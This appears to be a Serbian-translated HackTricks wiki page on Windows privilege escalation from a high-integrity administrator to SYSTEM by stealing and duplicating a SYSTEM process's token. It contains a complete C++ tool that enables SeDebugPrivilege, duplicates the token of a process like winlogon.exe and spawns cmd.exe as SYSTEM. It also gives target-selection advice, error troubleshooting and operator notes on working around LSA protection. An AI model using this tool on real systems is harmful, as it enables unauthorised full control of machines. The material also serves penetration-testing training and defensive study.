# <span class="translation-source-anchor" id="seimpersonate-from-high-to-system"></span>SeImpersonate од високог до системског нивоа

{{#include ../../banners/hacktricks-training.md}}

Ова страница говори о **ручном** начину преласка са **администраторског процеса високог интегритета** на **`NT AUTHORITY\SYSTEM`** тако што се **отвори незаштићени SYSTEM процес, дуплира његов токен и покрене подређени процес са тим токеном**.

Ако имате само **`SeImpersonatePrivilege`** / **`SeAssignPrimaryTokenPrivilege`** , али **не можете да отворите одговарајући SYSTEM процес**, приступ преко **Potato-а / именоване цеви** обично је поузданији:

{{#ref}}
named-pipe-client-impersonation.md
{{#endref}}

{{#ref}}
roguepotato-and-printspoofer.md
{{#endref}}

Ако вам није потребан само `SYSTEM`, већ **SYSTEM токен са што више привилегија**, погледајте и:

{{#ref}}
sedebug-+-seimpersonate-copy-token.md
{{#endref}}

## <span class="translation-source-anchor" id="quick-triage"></span>Brza trijaža

Пре покушаја крађе токена, брзо проверите контекст:

```cmd
whoami /groups | findstr /i "high mandatory"
whoami /priv | findstr /i "SeDebugPrivilege SeImpersonatePrivilege SeAssignPrimaryTokenPrivilege"
```

Praktične napomene:

- Администраторски токен **високог интегритета** обично је довољан да **омогући `SeDebugPrivilege`** и отвори многе незаштићене SYSTEM процесе.
- Позивалац мора да има **`CreateProcessWithTokenW` захтева `SeImpersonatePrivilege`** . Ако тај API не успе са грешком `1314`, пређите на `CreateProcessAsUserW` након што већ дуплирате SYSTEM примарни токен.
- На савременим верзијама Windows-а, **`lsass.exe` је често лоша мета** јер **LSA заштита / PPL** блокира приступ чак и администраторима са `SeDebugPrivilege`. Предност дајте процесима **`winlogon.exe`**, **`wininit.exe`**, **`services.exe`** или раном **`svchost.exe`** процесу који се извршава као SYSTEM.
- Немају сви SYSTEM процеси подједнако користан токен. Ако добијете SYSTEM, али приметите да недостају привилегије, покушајте са другим SYSTEM процесом уместо да претпоставите да техника не функционише.

## <span class="translation-source-anchor" id="pick-the-pid-carefully"></span>Пажљиво изаберите PID

Најлакши начин да ово поуздано функционише јесте да **изаберете SYSTEM процес чија DACL листа дозвола заиста дозвољава администраторима да упитају процес и дуплирају његов токен**.

Добри кандидати за почетно тестирање:

- `winlogon.exe`
- `wininit.exe`
- `services.exe`
- неки рани примерци `svchost.exe` који се извршавају као SYSTEM

Подразумевано избегавајте:

- `lsass.exe` на системима где је омогућен **RunAsPPL / LSA заштита**
- заштићене процесе / процесе осетљиве са безбедносног становишта који враћају `Access denied` чак и након омогућавања `SeDebugPrivilege`

Кандидатске процесе и њихове токене/ACL-ове можете да прегледате помоћу програма **Process Explorer** или **Process Hacker** покренутог са повишеним привилегијама.

### <span class="translation-source-anchor" id="code"></span>Kod

Следећи код преузет је из [овог чланка о приступним токенима](https://medium.com/@seemant.bisht24/understanding-and-abusing-access-tokens-part-ii-b9069f432962). Прихвата **ID процеса као аргумент** и покреће командну љуску **као корисник** тог процеса.<sup>[[3]](#references)</sup>\
У процесу високог интегритета можете да **наведете PID процеса који се извршава као System** (као што су `winlogon`, `wininit`) и покренете `cmd.exe` као SYSTEM.<sup>[[3]](#references)</sup>

```cpp
impersonateuser.exe 1234
```

```cpp:impersonateuser.cpp
// From https://securitytimes.medium.com/understanding-and-abusing-access-tokens-part-ii-b9069f432962

#include <windows.h>
#include <iostream>
#include <Lmcons.h>
BOOL SetPrivilege(
	HANDLE hToken,          // access token handle
	LPCTSTR lpszPrivilege,  // name of privilege to enable/disable
	BOOL bEnablePrivilege   // to enable or disable privilege
)
{
	TOKEN_PRIVILEGES tp;
	LUID luid;
	if (!LookupPrivilegeValue(
		NULL,            // lookup privilege on local system
		lpszPrivilege,   // privilege to lookup
		&luid))        // receives LUID of privilege
	{
		printf("[-] LookupPrivilegeValue error: %u\n", GetLastError());
		return FALSE;
	}
	tp.PrivilegeCount = 1;
	tp.Privileges[0].Luid = luid;
	if (bEnablePrivilege)
		tp.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;
	else
		tp.Privileges[0].Attributes = 0;
	// Enable the privilege or disable all privileges.
	if (!AdjustTokenPrivileges(
		hToken,
		FALSE,
		&tp,
		sizeof(TOKEN_PRIVILEGES),
		(PTOKEN_PRIVILEGES)NULL,
		(PDWORD)NULL))
	{
		printf("[-] AdjustTokenPrivileges error: %u\n", GetLastError());
		return FALSE;
	}
	if (GetLastError() == ERROR_NOT_ALL_ASSIGNED)
	{
		printf("[-] The token does not have the specified privilege. \n");
		return FALSE;
	}
	return TRUE;
}
std::string get_username()
{
	TCHAR username[UNLEN + 1];
	DWORD username_len = UNLEN + 1;
	GetUserName(username, &username_len);
	std::wstring username_w(username);
	std::string username_s(username_w.begin(), username_w.end());
	return username_s;
}
int main(int argc, char** argv) {
	// Print whoami to compare to thread later
	printf("[+] Current user is: %s\n", (get_username()).c_str());
	// Grab PID from command line argument
	char* pid_c = argv[1];
	DWORD PID_TO_IMPERSONATE = atoi(pid_c);
	// Initialize variables and structures
	HANDLE tokenHandle = NULL;
	HANDLE duplicateTokenHandle = NULL;
	STARTUPINFO startupInfo;
	PROCESS_INFORMATION processInformation;
	ZeroMemory(&startupInfo, sizeof(STARTUPINFO));
	ZeroMemory(&processInformation, sizeof(PROCESS_INFORMATION));
	startupInfo.cb = sizeof(STARTUPINFO);
	// Add SE debug privilege
	HANDLE currentTokenHandle = NULL;
	BOOL getCurrentToken = OpenProcessToken(GetCurrentProcess(), TOKEN_ADJUST_PRIVILEGES, &currentTokenHandle);
	if (SetPrivilege(currentTokenHandle, L"SeDebugPrivilege", TRUE))
	{
		printf("[+] SeDebugPrivilege enabled!\n");
	}
	// Call OpenProcess(), print return code and error code
	HANDLE processHandle = OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, true, PID_TO_IMPERSONATE);
	if (GetLastError() == NULL)
		printf("[+] OpenProcess() success!\n");
	else
	{
		printf("[-] OpenProcess() Return Code: %i\n", processHandle);
		printf("[-] OpenProcess() Error: %i\n", GetLastError());
	}
	// Call OpenProcessToken(), print return code and error code
	BOOL getToken = OpenProcessToken(processHandle, MAXIMUM_ALLOWED, &tokenHandle);
	if (GetLastError() == NULL)
		printf("[+] OpenProcessToken() success!\n");
	else
	{
		printf("[-] OpenProcessToken() Return Code: %i\n", getToken);
		printf("[-] OpenProcessToken() Error: %i\n", GetLastError());
	}
	// Impersonate user in a thread
	BOOL impersonateUser = ImpersonateLoggedOnUser(tokenHandle);
	if (GetLastError() == NULL)
	{
		printf("[+] ImpersonatedLoggedOnUser() success!\n");
		printf("[+] Current user is: %s\n", (get_username()).c_str());
		printf("[+] Reverting thread to original user context\n");
		RevertToSelf();
	}
	else
	{
		printf("[-] ImpersonatedLoggedOnUser() Return Code: %i\n", getToken);
		printf("[-] ImpersonatedLoggedOnUser() Error: %i\n", GetLastError());
	}
	// Call DuplicateTokenEx(), print return code and error code
	BOOL duplicateToken = DuplicateTokenEx(tokenHandle, MAXIMUM_ALLOWED, NULL, SecurityImpersonation, TokenPrimary, &duplicateTokenHandle);
	if (GetLastError() == NULL)
		printf("[+] DuplicateTokenEx() success!\n");
	else
	{
		printf("[-] DuplicateTokenEx() Return Code: %i\n", duplicateToken);
		printf("[-] DupicateTokenEx() Error: %i\n", GetLastError());
	}
	// Call CreateProcessWithTokenW(), print return code and error code
	BOOL createProcess = CreateProcessWithTokenW(duplicateTokenHandle, LOGON_WITH_PROFILE, L"C:\\Windows\\System32\\cmd.exe", NULL, 0, NULL, NULL, &startupInfo, &processInformation);
	if (GetLastError() == NULL)
		printf("[+] Process spawned!\n");
	else
	{
		printf("[-] CreateProcessWithTokenW Return Code: %i\n", createProcess);
		printf("[-] CreateProcessWithTokenW Error: %i\n", GetLastError());
	}
	return 0;
}
```

## <span class="translation-source-anchor" id="useful-api--access-right-notes"></span>Korisne napomene o API-ju i pravima pristupa

Primer koristi `MAXIMUM_ALLOWED`, ali je za stvarne operacije korisno imati na umu koja su minimalna potrebna prava:

- Za `OpenProcessToken()` potrebno je samo da je **ručka procesa** otvorena sa pravom **`PROCESS_QUERY_LIMITED_INFORMATION`**.
- Da biste koristili `CreateProcessWithTokenW()`, **ručka primarnog tokena** mora imati prava **`TOKEN_QUERY | TOKEN_DUPLICATE | TOKEN_ASSIGN_PRIMARY`**.<sup>[[1]](#references)</sup>
- `DuplicateTokenEx()` mora da kreira **primarni token** (`TokenPrimary`), a ne samo token za lažno predstavljanje.
- Ako ste već preuzeli identitet SYSTEM-a, a `CreateProcessWithTokenW()` i dalje ne uspeva uz grešku `1314`, pokušajte umesto toga sa `CreateProcessAsUserW()`.

To znači da je **otvaranje ciljnog procesa sa pravom `PROCESS_ALL_ACCESS` obično nepotrebno i upadljivije** nego da zatražite samo prava potrebna za ispitivanje tokena.

## <span class="translation-source-anchor" id="error"></span>Грешка

Ponekad možete pokušati da preuzmete identitet System-a, ali to neće uspeti i prikazaće se izlaz poput sledećeg:

```cpp
[+] OpenProcess() success!
[+] OpenProcessToken() success!
[-] ImpersonatedLoggedOnUser() Return Code: 1
[-] ImpersonatedLoggedOnUser() Error: 5
[-] DuplicateTokenEx() Return Code: 0
[-] DupicateTokenEx() Error: 5
[-] CreateProcessWithTokenW Return Code: 0
[-] CreateProcessWithTokenW Error: 1326
```

To znači da, čak i ako radite na nivou visokog integriteta, **nemate dovoljno dozvola** za taj proces/token.\
Proverimo trenutne administratorske dozvole nad procesima `svchost.exe` pomoću programa **Process Explorer** (možete koristiti i **Process Hacker**):

1. Izaberite proces `svchost.exe`
2. Kliknite desnim tasterom miša --> Properties
3. Na kartici „Security“ kliknite na dugme „Permissions“ u donjem desnom uglu
4. Kliknite na „Advanced“
5. Izaberite „Administrators“ i kliknite na „Edit“
6. Kliknite na „Show advanced permissions“

![Kôd - Greška: 6. Kliknite na „Show advanced permissions“](<../../images/image (437).png>)

Prethodna slika prikazuje sva prava koja „Administrators“ imaju nad izabranim procesom (kao što vidite, u slučaju procesa `svchost.exe` imaju samo pravo „Query“)

Pogledajte koja prava „Administrators“ imaju nad procesom `winlogon.exe`:

![Kôd - Greška: Pogledajte koja prava „Administrators“ imaju nad procesom winlogon.exe](<../../images/image (1102).png>)

U tom procesu „Administrators“ mogu da „čitaju memoriju“ i „čitaju dozvole“, što verovatno administratorima omogućava da preuzmu identitet pomoću tokena koji koristi ovaj proces.

### <span class="translation-source-anchor" id="common-failure-causes"></span>Uobičajeni uzroci grešaka

- **`OpenProcess()` / `OpenProcessToken()` -> `5 (Access denied)`**: DACL procesa vam blokira pristup ili je cilj **zaštićen/PPL**. Izaberite drugi SYSTEM proces.
- **`DuplicateTokenEx()` -> `5 (Access denied)`**: ručka tokena je otvorena bez dovoljno prava ili DACL ciljnog tokena sprečava njegovo dupliranje.
- **`CreateProcessWithTokenW()` -> `1314`**: позивалац тренутно нема омогућен **`SeImpersonatePrivilege`** . Покушајте прво да га омогућите или употребите `CreateProcessAsUserW()` са дуплираним примарним токеном.
- **`CreateProcessWithTokenW()` -> `1326`** након претходних неуспеха: то често само значи да претходни корак дуплирања токена или имперсонације није успео, па нема употребљивог примарног токена за покретање подређеног процеса.

## <span class="translation-source-anchor" id="operator-notes"></span>Napomene za operatera

- Ова техника је одлична када већ имате **локалну администраторску улогу и висок ниво интегритета** и само желите брз, ручни пут до налога SYSTEM, без покретања услуге или ланца принудног активирања именованом цеви.
- У ојачаним окружењима Windows 11 / Server, **заштита LSA је све чешћа**, па је ток рада који претпоставља да је `lsass.exe` увек читљив непоуздан. **`winlogon.exe` / `wininit.exe` / `services.exe` су обично бољи први избори**.<sup>[[2]](#references)</sup>
- Ако се нађете у контексту **услужног налога** уместо на администраторској радној површини са повишеним привилегијама, **породица Potato** је обично прикладнија од овде описаног поступка.



## <span class="translation-source-anchor" id="references"></span>Literatura

- [1] [Microsoft: CreateProcessWithTokenW](https://learn.microsoft.com/en-us/windows/win32/api/winbase/nf-winbase-createprocesswithtokenw)
- [2] [SensePost: Злоупотреба Windows токена за компромитовање Active Directory-ја без приступа LSASS-у](https://sensepost.com/blog/2022/abusing-windows-tokens-to-compromise-active-directory-without-touching-lsass/)
- [3] [Разумевање и злоупотреба токена процеса — II део](https://medium.com/@seemant.bisht24/understanding-and-abusing-access-tokens-part-ii-b9069f432962)

{{#include ../../banners/hacktricks-training.md}}
